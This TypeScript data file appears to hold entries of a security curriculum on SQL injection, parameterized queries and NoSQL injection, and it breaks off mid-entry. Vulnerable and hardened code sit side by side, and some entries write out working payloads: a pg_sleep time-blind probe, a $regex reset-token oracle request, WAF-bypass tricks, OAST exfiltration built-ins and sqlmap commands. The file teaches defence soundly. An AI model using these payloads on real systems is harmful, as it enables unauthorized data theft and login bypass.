import type { Technique } from "@/types/curriculum";

export const stage1aTechniques: Technique[] = [
  {
    id: 1,
    slug: "01-sql-injection",
    stageId: 1,
    title: "SQL Injection (SQLi - Error, Boolean, Time-Blind, OAST)",
    type: "Offensive",
    difficulty: "Foundation",
    summary:
      "In SQL injection (SQLi), attackers send Structured Query Language code through unsanitized input to change query logic, bypass login, map the schema, and steal records.",
    mentalModel:
      "The app mixes SQL syntax and untrusted data in one string. The parser cannot separate them, so quotes, comments, and operators break out of the literal and rewrite the query tree.",
    instantExamples: {
      small:
        "Interpolating `req.query.status` into raw SQL mixes syntax with data; `pool.query(\"SELECT id FROM orders WHERE status=$1\", [status])` keeps user input literal.",
      tricky:
        "Safe `WHERE status=$1` still breaks when `?sort=` interpolates an unvalidated identifier into `ORDER BY`; map sort keys via a static `Map`.",
    },
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2.4 (Parameterized Database Queries)",
      "CWE-89 (SQL Injection)",
      "MITRE ATT&CK T1190 (Exploit Public-Facing Application)",
    ],
    subtopics: [
      {
        title: "In-Band Extraction (Error-Based & UNION)",
        explanation:
          "When query results or verbose database errors are reflected in the HTTP response, attackers use UNION SELECT statements (matching column count and compatible types) or forced type-conversion errors to dump table names and sensitive columns directly.",
        keyMechanism:
          "Match column count via ORDER BY probing or NULL padding, then align types to read metadata tables like information_schema.columns.",
        example:
          "Echoing raw driver errors or extra columns leaks schema metadata directly; returning generic HTTP `500` responses and binding parameters closes the channel.",
      },
      {
        title: "Boolean-Based Blind Inference",
        explanation:
          "When an application hides raw database errors and rows but changes its response behavior (HTTP status, content length, or wording) based on whether a condition evaluates true or false, attackers extract data one bit or character at a time.",
        keyMechanism:
          "Inject conditional predicates such as AND ASCII(SUBSTRING((SELECT ...),1,1))>77 and perform binary search across the character space.",
        example:
          "Differential `HTTP 200` versus `HTTP 404` responses expose a 1-bit predicate oracle; uniform error shapes plus `$1` bind parameters close it.",
      },
      {
        title: "Time-Based Blind Extraction",
        explanation:
          "When responses are identical regardless of query outcome (such as asynchronous logging or silent password resets), attackers force the database thread to sleep conditionally so response latency acts as a 1-bit oracle.",
        keyMechanism:
          "Use engine-specific delay primitives like pg_sleep(5), SLEEP(5), or WAITFOR DELAY '0:0:5' inside CASE WHEN predicates.",
        example:
          "Even constant `HTTP 200` endpoints leak state through response latency; protocol-level binding (`pool.query(sql, [val])`) prevents delay functions from executing.",
      },
      {
        title: "Out-of-Band (OAST) Exfiltration",
        explanation:
          "For non-blocking queries or strict latency-capped endpoints, testers trigger database-initiated DNS or HTTP lookups to a tester-controlled OAST domain with query results embedded as subdomain labels. This only works when the database host has outbound DNS or HTTP egress.",
        keyMechanism:
          "Engine features that touch the network: SQL Server `xp_dirtree` with a UNC path, Oracle `UTL_HTTP` / `UTL_INADDR`, MySQL `LOAD_FILE()` with a UNC path on Windows, PostgreSQL `COPY ... TO PROGRAM` (superuser or `pg_execute_server_program` only).",
        example:
          "Unrestricted database egress enables `DNS` or `HTTP` data exfiltration; deny outbound traffic from the DB subnet and revoke network built-ins (`COPY ... TO PROGRAM`).",
      },
      {
        title: "Authentication Bypass and Database Fingerprinting",
        explanation:
          "Login queries built by concatenation let a tautology or comment truncate the password predicate. Before deeper extraction, testers fingerprint the engine and version because syntax, comment styles, and delay functions differ between PostgreSQL, MySQL, SQL Server, Oracle, and SQLite.",
        keyMechanism:
          "Compare engine-specific behavior: `version()` (PostgreSQL/MySQL), `@@version` (SQL Server/MySQL), `banner FROM v$version` (Oracle), `sqlite_version()`; string concat `||` vs `+` vs `CONCAT()`; comments `--`, `#`, `/* */`.",
        example:
          "Concatenated login predicates let injected syntax bypass password checks; query by bound `email=$1` and verify password hashes in application code.",
      },
      {
        title: "Stacked Queries and Privilege Escalation Paths",
        explanation:
          "Some drivers accept multiple statements per call (SQL Server, PostgreSQL simple query protocol, MySQL with `multipleStatements: true`). Stacked queries turn a read-only injection into writes, and a high-privilege DB role can reach OS command execution.",
        keyMechanism:
          "Append `; <statement>` only where the driver allows multi-statements; impact depends on the DB role, so least-privilege accounts and disabled multi-statement modes cap the blast radius.",
        example:
          "Driver modes like `multipleStatements: true` turn read flaws into writes; disable multi-statements and scope the app to a least-privilege `SELECT`/`INSERT`/`UPDATE` role.",
      },
    ],
    practicalExample: {
      title: "Detecting and Exploiting Blind SQLi vs. Parameterized Query Behavior",
      scenario:
        "An e-commerce API searches orders by invoice status using raw string interpolation, allowing boolean and time-blind extraction even when database errors are suppressed.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "orders-search.vulnerable.ts",
        code: `import type { Request, Response } from "express";
import { pool } from "./db";

export async function findOrders(req: Request, res: Response) {
  const status = String(req.query.status ?? "open");
  // Trust boundary failure: untrusted query string interpolated into SQL syntax
  const sql = \`SELECT id, total_cents FROM orders WHERE status = '\${status}' LIMIT 25\`;
  const result = await pool.query(sql);
  return res.json({ count: result.rowCount, items: result.rows });
}

// Attacker Boolean & Time-Blind probes against /api/orders?status=...:
// open' AND (SELECT CASE WHEN (SUBSTRING(current_user,1,1)='p') THEN pg_sleep(4) ELSE pg_sleep(0) END) IS NULL--`,
        annotation:
          "Interpolating req.query.status lets a single quote terminate the string literal and append arbitrary SQL predicates, including pg_sleep() timing oracles.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "orders-search.safe.ts",
        code: `import type { Request, Response } from "express";
import { pool } from "./db";

const ALLOWED_STATUS = new Set(["open", "paid", "refunded", "cancelled"]);

export async function findOrders(req: Request, res: Response) {
  const raw = req.query.status ?? "open";
  // Reject arrays (?status=a&status=b) and unknown values before touching the DB
  if (typeof raw !== "string" || !ALLOWED_STATUS.has(raw)) {
    return res.status(400).json({ error: "invalid status" });
  }
  try {
    // Value travels as a bind parameter ($1); SQL text is a constant
    const result = await pool.query(
      "SELECT id, total_cents FROM orders WHERE status = $1 AND tenant_id = $2 LIMIT 25",
      [raw, res.locals.tenantId],
    );
    return res.json({ count: result.rowCount, items: result.rows });
  } catch {
    // Generic error: no driver message, no SQL text reflected to the client
    return res.status(500).json({ error: "internal error" });
  }
}`,
        annotation:
          "The SQL text is a constant and `status` is sent as a protocol-level bind value, so quotes and `pg_sleep()` stay inert data. The enum allowlist rejects payloads early, the type check blocks parameter-pollution arrays, and the generic catch removes the error-based oracle.",
      },
      walkthrough: [
        "Submit a single-quote probe (' or '') and compare status codes, body sizes, and latency against a baseline valid input.",
        "Confirm injection control by sending semantically equivalent true and false boolean expressions (' AND 'a'='a vs ' AND 'a'='b) and observing differential output.",
        "If output is invariant, switch to a conditional time delay (pg_sleep / SLEEP) or an OAST DNS callback if outbound database egress is permitted.",
        "Verify remediation by confirming that injected SQL syntax is rejected with HTTP 400 by the allowlist, and that payloads which pass validation are bound as data with constant execution time.",
      ],
    },
    caveats: [
      {
        title: "Suppressed errors do not remove the oracle",
        detail:
          "Hiding stack traces only removes error-based extraction. Boolean differences in row counts or response size and timing differences still leak data. The only real fix is parameterization at every sink.",
        example:
          "Masking database exceptions with a generic HTTP `200` empty state still leaves row-count and latency differentials observable unless the query is parameterized.",
      },
      {
        title: "Prepared statements do not protect SQL identifiers",
        detail:
          "Bind parameters ($1, ?) only represent scalar values. Interpolating column names in ORDER BY, table names, or ASC/DESC keywords still reintroduces SQL injection unless mapped through a strict server-side allowlist.",
        example:
          "Binding a filter value with `$1` does not protect a dynamic table or sort column, which must be selected from a fixed server-side `Map`.",
      },
      {
        title: "Time-based probes distort under network jitter and connection pools",
        detail:
          "A single 5-second delay probe frequently causes false positives on noisy networks or locks a shared connection pool. Production testing must compare multiple samples against baseline p95 latency and minimize sleep durations.",
        example:
          "Conditional delay probes distort under p95 jitter and can starve a shared `pool` unless bounded by strict `statement_timeout` limits.",
      },
      {
        title: "WAF signature rules are trivially bypassed",
        detail:
          "Relying on WAF regexes for UNION SELECT or SLEEP fails against inline SQL comments (/*!50000UNION*/), whitespace alternatives (%0a, /**/), scientific notation (1e0AND), and Unicode case folding.",
        example:
          "Signature WAF rules miss SQL dialect comments and alternate whitespace, whereas server-side bind placeholders (`$1`, `?`) block injection at the parser.",
      },
    ],
    edgeCases: [
      {
        title: "Second-Order SQL Injection",
        scenario:
          "Registration safely inserts a username like admin'-- using a parameterized query, so no immediate exploit occurs. Later, a background export job or password-change query reads the stored username from the database and concatenates it directly into an unparameterized SQL statement.",
        mitigation:
          "Parameterize every database query across all internal batch jobs, triggers, and stored procedures, treating database-resident strings as untrusted input.",
        example:
          "A value stored safely via `INSERT ... VALUES ($1)` still alters SQL later if a batch job interpolates that column into an unparameterized `SELECT`.",
      },
      {
        title: "ORDER BY and Dynamic Identifier Injection",
        scenario:
          "A table endpoint binds filter values with $1 but interpolates ?sort=created_at directly after ORDER BY. An attacker passes (CASE WHEN (SELECT current_setting('is_superuser'))='on' THEN id ELSE total_cents END) to leak secrets via row ordering.",
        mitigation:
          "Map incoming sort keys and directions through an explicit static lookup dictionary (e.g., Map<string, string>) and reject unknown keys with HTTP 400.",
        example:
          "Interpolating an unvalidated `?sort=` parameter directly after `ORDER BY` turns row ordering into an inference channel unless restricted to a static column lookup.",
      },
      {
        title: "Database Column Truncation & Multi-Byte Smuggling",
        scenario:
          "In older permissive SQL modes or legacy charsets (GBK/SJIS), an attacker submits a string padded to the column width ending with a backslash or multi-byte prefix, causing the database to truncate trailing characters or swallow the closing quote.",
        mitigation:
          "Enforce UTF-8 end-to-end, enable strict SQL modes (STRICT_ALL_TABLES), validate maximum lengths before persistence, and never concatenate stored values into SQL.",
        example:
          "Permissive truncation and legacy charsets break quoting boundaries; enforce `UTF-8`, `STRICT_ALL_TABLES`, and bound parameters end to end.",
      },
      {
        title: "Injection in Non-Obvious Inputs (Headers, Cookies, JSON Keys)",
        scenario:
          "Analytics middleware logs `User-Agent` or `X-Forwarded-For` into SQL by concatenation, or a JSON filter API builds `WHERE <key> = $1` from client-supplied object keys. Scanners that only fuzz query parameters miss these sinks.",
        mitigation:
          "Fuzz every input channel (headers, cookies, JSON keys, multipart field names) and enforce a SAST rule that flags any non-constant first argument to `query()`, `execute()`, or `raw()`.",
        example:
          "Logging an untrusted `User-Agent` header or interpolating client JSON object keys into `WHERE` clauses creates hidden sinks outside standard query parameters.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "Requests with SQL metacharacters plus keywords in parameters (`'`, `--`, `/*`, `UNION SELECT`, `SLEEP(`, `pg_sleep`, `WAITFOR DELAY`, `xp_dirtree`) after URL decoding. Alert when one client sends more than 20 such requests in 5 minutes. False positives: names like O'Brien and free-text search boxes.",
        example:
          "Edge telemetry alerts when one client crosses the decoded SQL-anomaly threshold on `GET /api/orders`.",
      },
      {
        source: "Database logs (PostgreSQL log_min_error_statement, MySQL general/error log, SQL Server Extended Events)",
        signal:
          "Spikes in syntax errors (SQLSTATE 42601, MySQL 1064, SQL Server 102/105) from the application role, queries touching `information_schema` or `pg_catalog` from an OLTP role, or statement durations clustered at round values like 5s or 10s that point to sleep probes.",
        example:
          "Database audit telemetry flags a burst of parser syntax errors and `information_schema` reads from the OLTP role.",
      },
      {
        source: "APM / application error telemetry",
        signal:
          "Bursts of HTTP 500 responses on one endpoint correlated with driver exceptions (`unterminated quoted string`, `syntax error at or near`). Also response-size variance on a fixed endpoint from a single client, which suggests boolean inference.",
        example:
          "APM alerts on clustered HTTP `500` driver parse exceptions paired with abnormal response-size variance from one source.",
      },
      {
        source: "DNS resolver / egress firewall logs",
        signal:
          "Database servers issuing DNS lookups or SMB/HTTP connections to external domains (OAST exfiltration). DB hosts rarely need internet egress, so alert on any external lookup from the DB subnet.",
        example:
          "Egress telemetry alerts whenever a `db-subnet` host initiates an external `DNS` or `HTTP` connection.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a local lab with Docker (`docker run -p 8080:80 vulnerables/web-dvwa` or OWASP Juice Shop), plus PortSwigger Web Security Academy SQL Injection labs covering UNION extraction, blind boolean conditional responses, time delays, and OAST DNS lookups against PostgreSQL and MySQL targets.",
      tools: ["Burp Suite Community Edition", "sqlmap", "psql / sqlite3", "Nuclei", "DVWA / OWASP Juice Shop (Docker)"],
      verificationSteps: [
        "Demonstrate a differential boolean probe (true vs. false) that alters application behavior without triggering a 500 error.",
        "Fingerprint the database version and current database user in the lab using blind conditional timing or an OAST callback.",
        "Run `sqlmap -u 'http://localhost:8080/api/orders?status=open' --batch --level=3` before and after the fix; confirm it reports injectable before and no injectable parameters after.",
        "Confirm in proxy logs that the parameterized version returns HTTP 400 for non-allowlisted values and identical timing for all injection payloads.",
        "Confirm the WAF or DB log detection rule fires on the attack run and stays quiet during a normal functional test run.",
      ],
    },
    relatedIds: [2, 5, 30, 81],
  },
  {
    id: 2,
    slug: "02-parameterized-queries-safe-orm",
    stageId: 1,
    title: "Parameterized Queries & Safe ORM Binding",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Keep compiled SQL command structure and untrusted data apart, using protocol-level bind parameters and safe Object-Relational Mapper (ORM) query builders.",
    mentalModel:
      "The app sends a query template with placeholders ($1, ?, :name) plus values in separate protocol fields. The database parses the template first, so bound values stay literals and never become SQL grammar. The control fails only where code builds SQL text from strings: raw escape hatches, identifiers, and dynamic SQL in stored procedures.",
    instantExamples: {
      small:
        "Passing `pool.query(\"SELECT id FROM orders WHERE status = $1\", [status])` separates SQL structure from data so quotes remain literal text.",
      tricky:
        "Calling `prisma.$queryRawUnsafe()` with interpolated text or building dynamic SQL inside a stored procedure bypasses ORM parameterization completely.",
    },
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2.4 (Parameterized Database Queries)",
      "CWE-89 (SQL Injection)",
      "OWASP SQL Injection Prevention Cheat Sheet",
    ],
    subtopics: [
      {
        title: "Protocol-Level Prepared Statements",
        explanation:
          "Database wire protocols (such as PostgreSQL Extended Query Parse/Bind/Execute) parse the SQL AST independently from parameter payloads, guaranteeing that quotes, semicolons, and comments inside values cannot alter query semantics.",
        keyMechanism:
          "Prefer native binding: node-postgres `query(text, values)` uses the extended protocol; in mysql2 use `execute()` (server-side prepare) rather than `query()` (client-side escaping); in PHP PDO set `PDO::ATTR_EMULATE_PREPARES => false`.",
        example:
          "Using `mysql2` `execute()` or PHP PDO with `PDO::ATTR_EMULATE_PREPARES => false` enforces server-side parsing separate from parameter binding.",
      },
      {
        title: "Safe ORM Patterns vs. Raw Escape Hatches",
        explanation:
          "Modern ORMs (Prisma, Drizzle, SQLAlchemy, Entity Framework) parameterize standard model methods by default, but every ORM exposes raw escape hatches ($queryRawUnsafe, text(), whereRaw) that reintroduce SQLi if misused.",
        keyMechanism:
          "Use tagged template helpers (`Prisma.sql`, Drizzle `sql` template, SQLAlchemy `text()` with `:name` binds) whenever writing custom SQL clauses; never pass an interpolated string to `$queryRawUnsafe`, `knex.raw`, or `whereRaw`.",
        example:
          "A `Prisma.sql` tagged template automatically binds interpolated values as parameters, whereas concatenating into `$queryRawUnsafe` treats input as executable SQL.",
      },
      {
        title: "Identifier Allowlisting for Structural Clauses",
        explanation:
          "Because SQL syntax forbids bind parameters for table names, column names, ASC/DESC directions, or SQL keywords, dynamic sorting and filtering must resolve user strings against a static server-side map.",
        keyMechanism:
          "Translate user sort parameters via an immutable allowlist record and fall back to a safe default or return HTTP 400 on miss.",
        example:
          "Mapping `sortCol` through a `Map` of static `Prisma.raw()` tokens ensures unknown sort values fall back to `created_at` or return HTTP `400`.",
      },
      {
        title: "Least-Privilege DB Roles & Read Isolation",
        explanation:
          "Even if a subtle logic bug occurs in a legacy query, restricting application database roles prevents stacked administrative commands, file reads, or cross-schema tampering.",
        keyMechanism:
          "Separate read-only analytics users from OLTP write roles and revoke access to dangerous built-ins (xp_cmdshell, COPY PROGRAM, pg_read_file).",
        example:
          "Running the web tier under a least-privilege role without `DDL` or `COPY PROGRAM` grants contains impact if a raw query slips in.",
      },
    ],
    practicalExample: {
      title: "Hardening Dynamic Search and Sorting with Bind Parameters and Allowlist Maps",
      scenario:
        "An audit-log API filters by actor email, a list of event types, and a user-selected sort column and direction.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "audit-repo.vulnerable.ts",
        code: `import { prisma } from "./prisma";

export async function listAuditEvents(
  actor: string,
  sortCol: string,
  sortDir: string,
) {
  // Vulnerable: $queryRawUnsafe concatenates both value and identifier strings
  const query = \`
    SELECT id, action, created_at
    FROM audit_events
    WHERE actor_email = '\${actor}'
    ORDER BY \${sortCol} \${sortDir}
    LIMIT 50
  \`;
  return prisma.$queryRawUnsafe(query);
}`,
        annotation:
          "Using $queryRawUnsafe with template string interpolation exposes both the WHERE value and the ORDER BY clause to arbitrary SQL injection.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "audit-repo.safe.ts",
        code: `import { Prisma } from "@prisma/client";
import { prisma } from "./prisma";

const SORT_COLUMNS = new Map<string, Prisma.Sql>([
  ["created_at", Prisma.raw("created_at")],
  ["action", Prisma.raw("action")],
]);

const SORT_DIRS = new Map<string, Prisma.Sql>([
  ["asc", Prisma.raw("ASC")],
  ["desc", Prisma.raw("DESC")],
]);

export async function listAuditEvents(
  actor: string,
  sortCol: string,
  sortDir: string,
) {
  const safeCol = SORT_COLUMNS.get(sortCol) ?? Prisma.raw("created_at");
  const safeDir = SORT_DIRS.get(sortDir.toLowerCase()) ?? Prisma.raw("DESC");

  return prisma.$queryRaw\`
    SELECT id, action, created_at
    FROM audit_events
    WHERE actor_email = \${actor}
    ORDER BY \${safeCol} \${safeDir}
    LIMIT 50
  \`;
}`,
        annotation:
          "Prisma.$queryRaw tagged templates bind \${actor} as a wire parameter, while sortCol and sortDir only ever emit fixed static fragments from a Map lookup.",
      },
      walkthrough: [
        "Replace string-interpolated raw calls ($queryRawUnsafe / knex.raw concatenation) with tagged templates or explicit parameter arrays ($1, $2).",
        "Separate scalar values from structural SQL identifiers (column names, table names, sort directions).",
        "Resolve structural identifiers through an explicit server-side Map of pre-approved static SQL tokens, rejecting or defaulting unknown inputs.",
        "Enforce a SAST rule (e.g., Semgrep) in CI that blocks $queryRawUnsafe and non-literal SQL string construction.",
      ],
    },
    caveats: [
      {
        title: "Emulated prepares can still fail under exotic encodings",
        detail:
          "Drivers with client-side prepare emulation (such as legacy PHP PDO_MYSQL with ATTR_EMULATE_PREPARES=true) escape strings locally rather than using native binary protocol binding, creating risk if connection charsets mismatch.",
        example:
          "Leaving `PDO::ATTR_EMULATE_PREPARES => true` relies on client-side escaping and drifts when driver and database charsets mismatch.",
      },
      {
        title: "Stored procedures are not automatically safe",
        detail:
          "Calling a stored procedure with bound parameters only protects the outer call. If the procedure body builds dynamic SQL with EXEC(@sql) or EXECUTE IMMEDIATE without USING binds, SQL injection persists inside the database.",
        example:
          "Binding outer procedure arguments fails if the procedure body builds dynamic SQL via `EXEC(@sql)` instead of `sp_executesql`.",
      },
      {
        title: "LIKE wildcard amplification is not prevented by parameterization",
        detail:
          "Binding % or _ inside a parameterized LIKE $1 query prevents SQL syntax breakout but still allows expensive full-table wildcard scans (DoS) unless wildcard characters are escaped.",
        example:
          "A bound `LIKE $1` filter stops SQL syntax breakout but can still trigger full-table scans unless `%` and `_` characters are escaped.",
      },
    ],
    edgeCases: [
      {
        title: "Dynamic IN (...) Array Length Binding",
        scenario:
          "Developers often fall back to `.join(',')` string concatenation when binding a variable-length array inside `WHERE id IN (...)`.",
        mitigation:
          "Use database-native array parameters (`WHERE id = ANY($1::uuid[])` in PostgreSQL) or generate exact placeholder slots (`?,?,?`) paired with an array of bound values.",
        example:
          "Replacing string-joined ID lists with `WHERE id = ANY($1::uuid[])` binds variable-length arrays without constructing SQL text dynamically.",
      },
      {
        title: "JSONB Path and Operator Injection",
        scenario:
          "PostgreSQL queries accepting a user-supplied JSON key for `payload->>'key'` cannot bind the operator syntax safely via string interpolation.",
        mitigation:
          "Use parameterized JSON extraction functions (`jsonb_extract_path_text(payload, $1)`) or validate the JSON key against a strict allowlist.",
        example:
          "Using `jsonb_extract_path_text(payload, $1)` safely parameterizes JSON key lookups where interpolating into `payload->>'key'` would break.",
      },
      {
        title: "Table-Partition Routing by Tenant or Date",
        scenario:
          "Analytics services dynamically select shard tables like `events_2026_11` from request parameters.",
        mitigation:
          "Compute table suffixes strictly from validated Date/Enum objects or look up the exact table identifier in an internal metadata catalog before executing.",
        example:
          "Selecting a monthly partition table from a validated date catalog prevents user-controlled partition suffixes from altering the `FROM` clause.",
      },
      {
        title: "Dynamic SQL Inside Stored Procedures and Migrations",
        scenario:
          "The application binds `@name` correctly, but the T-SQL procedure runs `EXEC('SELECT * FROM users WHERE name = ''' + @name + '''')`. The outer call is safe while the inner dynamic SQL is injectable.",
        mitigation:
          "Inside procedures use `sp_executesql` with a parameter list (SQL Server), `EXECUTE ... USING` (PostgreSQL PL/pgSQL), or `EXECUTE IMMEDIATE ... USING` (Oracle). Use `quote_ident()` / `QUOTENAME()` for identifiers. Include procedure bodies in code review and SAST scope.",
        example:
          "Rewriting concatenated SQL inside a procedure to use `sp_executesql` or `EXECUTE ... USING` preserves parameter separation inside the database engine.",
      },
    ],
    detection: [
      {
        source: "CI pipeline logs (Semgrep / CodeQL)",
        signal:
          "New findings for non-literal SQL: `$queryRawUnsafe(`, `knex.raw(` with template interpolation, `cursor.execute(f\"...\")`, string `+` into `query()`. Alert on any new finding on the main branch and on rule suppressions (`nosemgrep`) added without a security reviewer.",
        example:
          "CI static analysis fails a pull request that introduces `$queryRawUnsafe` or string interpolation inside a database query call.",
      },
      {
        source: "PostgreSQL statement logs (log_statement / log_min_duration_statement)",
        signal:
          "Sample logs for the application role: `execute <unnamed>: ... $1` lines with a `DETAIL: parameters:` entry indicate binding. `statement:` lines containing user-shaped literals (emails, search terms) indicate concatenation drift. Track the ratio per service and alert when it rises.",
        example:
          "Statement log audits flag plain `statement:` entries containing inline user literals instead of parameterized `execute` calls with `DETAIL: parameters:`.",
      },
      {
        source: "WAF / DAST scan results (ZAP, Burp, Nuclei)",
        signal:
          "Scheduled scans reporting SQL syntax errors or timing differentials on endpoints marked as parameterized. Treat any positive as a control-failure incident. Common false positive: timing jitter on slow endpoints, so require two consistent samples.",
        example:
          "Scheduled DAST telemetry alerts when an endpoint marked parameterized shows repeatable `HTTP 500` or latency anomalies.",
      },
      {
        source: "Database error logs",
        signal:
          "SQL syntax errors (SQLSTATE 42601 / MySQL 1064) from the application role. A parameterized code path should almost never produce syntax errors from user input, so any burst points to a raw query.",
        example:
          "Database error telemetry alerts on clustered `SQLSTATE 42601` syntax-error spikes from a role restricted to bound queries.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Refactor a vulnerable Express/PostgreSQL service (run locally with `docker compose` using the `postgres:17` image) with dynamic filtering, sorting, and IN-lists into parameterized queries, then verify zero findings with Semgrep and sqlmap.",
      tools: ["Semgrep", "pg / Prisma", "sqlmap", "PostgreSQL (Docker)"],
      verificationSteps: [
        "Before refactoring, run sqlmap against the sort and filter parameters and record the injectable findings as the baseline.",
        "Inspect PostgreSQL logs with log_statement='all' to confirm incoming payloads appear as bound parameters ($1) rather than inline SQL text.",
        "Run sqlmap against search and sort parameters with --level=5 --risk=3 and confirm zero injectable vectors.",
        "Send `?sort=created_at;DROP TABLE x` and `?sort=unknown` and confirm the allowlist falls back to the default column or returns HTTP 400.",
        "Confirm CI SAST rules fail the build if any raw SQL concatenation or $queryRawUnsafe call is introduced.",
      ],
    },
    relatedIds: [1, 3, 5, 81],
  },
  {
    id: 3,
    slug: "03-nosql-injection",
    stageId: 1,
    title: "NoSQL Injection",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Abuse structured query operators, JSON object types, and server-side evaluation in document databases like MongoDB to bypass login or steal secrets.",
    mentalModel:
      "NoSQL databases do not use SQL text, so developers think they cannot be injected. But a JSON body parser turns untrusted input into nested objects, and query operators like $ne, $gt, or $regex then reach the query tree. An equality check becomes a boolean or pattern match.",
    instantExamples: {
      small:
        "Passing an unvalidated JSON object straight into `users.findOne(req.body)` lets query operators override equality; enforcing `z.string()` and `$eq` keeps lookups literal.",
      tricky:
        "Even GET routes without JSON bodies can receive nested operator objects when a query-string parser expands bracketed keys unless pinned to `simple` mode and strict schemas.",
    },
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2.4 (Parameterized Database Queries, incl. NoSQL)",
      "CWE-943 (Improper Neutralization of Special Elements in Data Query Logic)",
      "MITRE ATT&CK T1190 (Exploit Public-Facing Application)",
    ],
    subtopics: [
      {
        title: "Query Operator Injection ($ne, $gt, $in)",
        explanation:
          "By sending a JSON object such as {\"$ne\": null} instead of a plain string, an attacker alters a findOne({ email, password }) lookup to match any record where the password field is not null.",
        keyMechanism:
          "Type confusion between scalar strings and operator dictionaries inside MongoDB/Mongoose filter objects.",
        example:
          "Accepting a raw object instead of `z.string()` turns `findOne({ email, password })` into an operator match; wrap literals with `{ $eq: value }`.",
      },
      {
        title: "Query-String Nested Object Parsing (qs Abuse)",
        explanation:
          "Even GET endpoints without JSON bodies are vulnerable when frameworks like Express parse bracketed query keys (?token[$regex]=^a) into nested JavaScript objects.",
        keyMechanism:
          "Bracket notation in application/x-www-form-urlencoded or query strings produces structured operator objects automatically.",
        example:
          "Express 4 extended query parsing converts bracketed query keys into nested objects automatically; setting `app.set('query parser', 'simple')` blocks nested operator structures.",
      },
      {
        title: "Blind Extraction via $regex and Timing",
        explanation:
          "When authentication or lookup endpoints return different statuses or subtle errors on a match, attackers use $regex probes (^a, ^b, ...) to extract secret tokens, reset codes, or hidden fields character by character.",
        keyMechanism:
          "Anchor regular expressions (^prefix) with known-true user identifiers to perform linear or parallel character enumeration.",
        example:
          "Allowing pattern-matching operators against plaintext tokens creates a differential oracle; hashing tokens with SHA-256 and comparing via `timingSafeEqual` removes the database oracle.",
      },
      {
        title: "Server-Side JavaScript Evaluation ($where / $function)",
        explanation:
          "Operators such as $where, mapReduce, or $function execute JavaScript inside the database engine, allowing boolean inference, ReDoS/CPU exhaustion, or code execution if unsanitized strings are concatenated.",
        keyMechanism:
          "Inject JavaScript expressions into $where strings (e.g., `' || sleep(5000) || '`) to trigger time-blind extraction. Server-side JavaScript is deprecated in MongoDB 8.0 and can be disabled with `security.javascriptEnabled: false`.",
        example:
          "Disabling server-side JavaScript with `security.javascriptEnabled: false` eliminates database-engine script evaluation across the deployment.",
      },
      {
        title: "Driver and ODM Defensive Primitives",
        explanation:
          "The safe pattern is to make every user value a literal. Validation enforces primitive types, `$eq` wrappers make comparisons literal, and ODM options strip or neutralize operator keys before the query reaches the server.",
        keyMechanism:
          "Mongoose 6+: `mongoose.set('sanitizeFilter', true)` wraps `$`-prefixed objects in `$eq`; `strictQuery: true` drops unknown paths. Raw driver: wrap values in `{ $eq: value }` and reject keys that start with `$` or contain `.`.",
        example:
          "Enabling `mongoose.set('sanitizeFilter', true)` and wrapping raw driver filters in `{ $eq: value }` ensures user input cannot act as an operator key.",
      },
    ],
    practicalExample: {
      title: "Bypassing Password Reset Token Lookup via MongoDB Operator Injection",
      scenario:
        "A password reset verification endpoint looks up a user by email and resetToken directly from req.body without validating primitive string types.",
      vulnerableOrAttack: {
        language: "http",
        filename: "nosql-reset-bypass.http",
        code: `POST /api/auth/verify-reset HTTP/1.1
Host: app.example.internal
Content-Type: application/json

{
  "email": "admin@example.internal",
  "resetToken": { "$regex": "^9f3" }
}

# Vulnerable server code:
# const user = await users.findOne({ email: req.body.email, resetToken: req.body.resetToken });
# Token is stored in plaintext and compared by the database.
# HTTP 200 on prefix match vs 400 on miss gives a prefix oracle:
# a 64-char hex token falls in about 64 x 16 = 1,024 requests.`,
        annotation:
          "Sending an object with $regex instead of a string transforms an exact token equality check into a prefix oracle.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "verify-reset.safe.ts",
        code: `import crypto from "node:crypto";
import type { Request, Response } from "express";
import { z } from "zod";
import { usersCollection } from "./mongo";

const VerifyResetSchema = z.strictObject({
  email: z.email().max(254),
  resetToken: z.string().regex(/^[a-f0-9]{64}$/),
});

export async function verifyReset(req: Request, res: Response) {
  const parsed = VerifyResetSchema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid request payload" });
  }

  const { email, resetToken } = parsed.data;
  // $eq keeps the comparison literal even if validation is removed later
  const user = await usersCollection.findOne(
    { email: { $eq: email.toLowerCase() } },
    { projection: { resetTokenHash: 1, resetTokenExpiresAt: 1 } },
  );

  // Only a SHA-256 hash is stored; compare in constant time in the app, not in the DB
  const presented = crypto.createHash("sha256").update(resetToken).digest();
  const stored = Buffer.from(user?.resetTokenHash ?? "00".repeat(32), "hex");
  const match = stored.length === 32 && crypto.timingSafeEqual(presented, stored);
  if (!user || !match || user.resetTokenExpiresAt <= new Date()) {
    return res.status(401).json({ error: "Invalid or expired token" });
  }

  // Single use: burn the token immediately
  await usersCollection.updateOne(
    { _id: { $eq: user._id } },
    { $unset: { resetTokenHash: "", resetTokenExpiresAt: "" } },
  );
  return res.json({ verified: true });
}`,
        annotation:
          "A strict Zod schema rejects objects such as `{ \"$regex\": ... }` before database access, and `$eq` keeps the email lookup literal. The token is never used as a query predicate: the server stores only its SHA-256 hash and compares in constant time, so no prefix oracle exists. Expiry and single-use burn remove replay. Pair with per-account rate limiting.",
      },
      walkthrough: [
        "Test JSON and URL-encoded parameters by replacing scalar strings with {\"$ne\": \"\"} or query brackets param[$ne]=.",
        "Observe whether the database driver throws a cast error, accepts the operator object, or exposes differential responses.",
        "Where $regex is accepted, enumerate high-value secret fields (reset tokens, MFA backup codes, API keys) one character at a time.",
        "Validate defense by enforcing strict schema types (z.string()) and rejecting keys starting with $ or containing dots.",
      ],
    },
